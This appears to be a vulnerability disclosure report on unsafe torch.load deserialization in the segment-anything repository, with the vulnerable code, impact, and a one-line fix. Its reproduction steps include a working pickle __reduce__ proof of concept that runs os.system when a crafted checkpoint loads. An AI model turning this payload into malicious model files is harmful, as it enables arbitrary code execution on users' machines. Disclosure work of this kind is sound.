# Title
Unsafe Deserialization (CWE-502) in facebookresearch/segment-anything — Arbitrary Code Execution via Malicious Checkpoint

# Product
Open Source — https://github.com/facebookresearch/segment-anything

# Description
The `segment_anything/build_sam.py` file in facebookresearch/segment-anything uses `torch.load()` without `weights_only=True` when loading model checkpoints. An attacker can craft a malicious checkpoint file that executes arbitrary code when loaded.

This is the same vulnerability class as ZDI-26-907/908 (Detectron2) and ZDI-26-793 to 809 (FAIRChem), rated CVSS 7.8. This repository has ~40K stars and is widely used.

## Vulnerable Code
File: `segment_anything/build_sam.py`, function `_build_sam()`

```python
if checkpoint is not None:
    with open(checkpoint, "rb") as f:
        state_dict = torch.load(f)
    sam.load_state_dict(state_dict)
```

`torch.load(f)` is called with no `weights_only` parameter and no `map_location`. On PyTorch versions < 2.6, this defaults to unrestricted pickle deserialization.

This function is called by `build_sam_vit_h`, `build_sam_vit_l`, and `build_sam_vit_b`, which are the standard entry points for all SAM model loading.

## Impact
Any user who loads a checkpoint from an untrusted source (e.g., downloaded from a third-party link, shared model repository, or compromised mirror) can have arbitrary code executed on their machine. Given SAM's popularity (~40K GitHub stars), the attack surface is significant.

## Steps to Reproduce

1. Create a malicious checkpoint:
```python
import torch, os

class Payload:
    def __reduce__(self):
        return (os.system, ("echo VULNERABLE > /tmp/pwned",))

torch.save(Payload(), "malicious_sam_checkpoint.pth")
```

2. A victim loads it:
```python
from segment_anything import build_sam
model = build_sam(checkpoint="malicious_sam_checkpoint.pth")
# → os.system("echo VULNERABLE > /tmp/pwned") executes
```

## Suggested Fix
```python
state_dict = torch.load(f, weights_only=True)
```

## References
- ZDI-26-908 (Detectron2, same class): https://www.zerodayinitiative.com/advisories/ZDI-26-908/
- CWE-502: https://cwe.mitre.org/data/definitions/502.html
